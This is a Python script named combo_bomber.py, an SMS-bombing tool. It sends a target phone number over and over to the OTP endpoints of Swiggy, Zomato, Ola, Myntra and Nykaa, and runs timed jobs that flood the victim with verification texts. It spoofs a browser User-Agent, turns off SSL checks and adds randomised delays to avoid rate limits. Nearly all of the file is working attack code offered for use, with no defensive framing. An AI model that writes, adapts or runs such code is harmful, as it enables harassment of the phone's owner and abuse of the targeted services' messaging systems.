# combo_bomber.py
import asyncio
import random
import time
import aiohttp

class ComboBomber:
    def __init__(self, accounts: dict):
        self.accounts = accounts
        self.session = None
        self.jobs = {}

    async def start(self):
        self.session = aiohttp.ClientSession(
            timeout=aiohttp.ClientTimeout(total=10),
            connector=aiohttp.TCPConnector(ssl=False),
        )

    async def stop(self):
        if self.session:
            await self.session.close()

    async def _request(self, name, url, payload, is_json=True):
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Content-Type": "application/json" if is_json else "application/x-www-form-urlencoded",
            "Accept": "application/json, text/plain, */*"
        }
        try:
            if is_json:
                async with self.session.post(url, json=payload, headers=headers) as r:
                    if r.status in (200, 201):
                        txt = await r.text()
                        print(f"[{name}] OK: {txt[:150]}") # Log first 150 chars
                        return True
                    else:
                        print(f"[{name}] FAIL: {r.status}")
                        return False
            else:
                async with self.session.post(url, data=payload, headers=headers) as r:
                    if r.status == 200:
                        txt = await r.text()
                        print(f"[{name}] OK: {txt[:150]}")
                        return True
                    return False
        except Exception as e:
            print(f"[{name}] EXCEPTION: {str(e)}")
            return False

    async def _swiggy(self, phone):
        return await self._request("swiggy", "https://www.swiggy.com/dapi/auth/sms-otp", {"mobile": phone})

    async def _zomato(self, phone):
        return await self._request("zomato", "https://www.zomato.com/php/o2_api_handler.php", {"action": "send_otp", "phone": phone}, is_json=False)

    async def _ola(self, phone):
        return await self._request("ola", "https://api.olacabs.com/v1/otp", {"phone": phone})

    async def _myntra(self, phone):
        return await self._request("myntra", "https://www.myntra.com/gateway/v2/user/otp/generate", {"mobile": phone})

    async def _nykaa(self, phone):
        return await self._request("nykaa", "https://www.nykaa.com/appapi/v1/auth/send-otp", {"mobile": phone, "country_code": "91"})

    async def fire_round(self, phone: str) -> dict:
        results = {"sms_ok": 0}
        endpoints = [
            ("swiggy", self._swiggy),
            ("zomato", self._zomato),
            ("ola", self._ola),
            ("myntra", self._myntra),
            ("nykaa", self._nykaa),
        ]
        random.shuffle(endpoints)
        
        for name, fn in endpoints:
            try:
                ok = await fn(phone)
                if ok: results["sms_ok"] += 1
            except Exception:
                pass
            await asyncio.sleep(random.uniform(0.3, 1.0))
        return results

    async def bomb_timed(self, phone: str, duration: int, job_id: str, round_gap: float = 5.0, on_tick=None):
        start_time = time.time()
        end_time = start_time + duration
        self.jobs[job_id] = {"phone": phone, "start": start_time, "end": end_time, "duration": duration, "rounds": 0, "sms_total": 0, "stop": False}

        while time.time() < end_time and not self.jobs[job_id]["stop"]:
            result = await self.fire_round(phone)
            self.jobs[job_id]["rounds"] += 1
            self.jobs[job_id]["sms_total"] += result["sms_ok"]

            if on_tick:
                remaining = int(end_time - time.time())
                await on_tick(self.jobs[job_id], remaining, result)

            sleep_until = min(time.time() + round_gap + random.uniform(1.0, 3.0), end_time)
            while time.time() < sleep_until:
                if self.jobs[job_id]["stop"]: break
                await asyncio.sleep(0.5)

        final = self.jobs.pop(job_id)
        return {"rounds": final["rounds"], "voice_calls": 0, "sms_otps": final["sms_total"], "duration_actual": int(time.time() - start_time)}

    def stop(self, job_id):
        if job_id in self.jobs:
            self.jobs[job_id]["stop"] = True
            return True
        return False

    def status(self, job_id):
        j = self.jobs.get(job_id)
        if not j: return None
        return {"rounds": j["rounds"], "voice_total": 0, "sms_total": j["sms_total"], "remaining": max(0, int(j["end"] - time.time())), "elapsed": int(time.time() - j["start"]), "duration": j["duration"]}
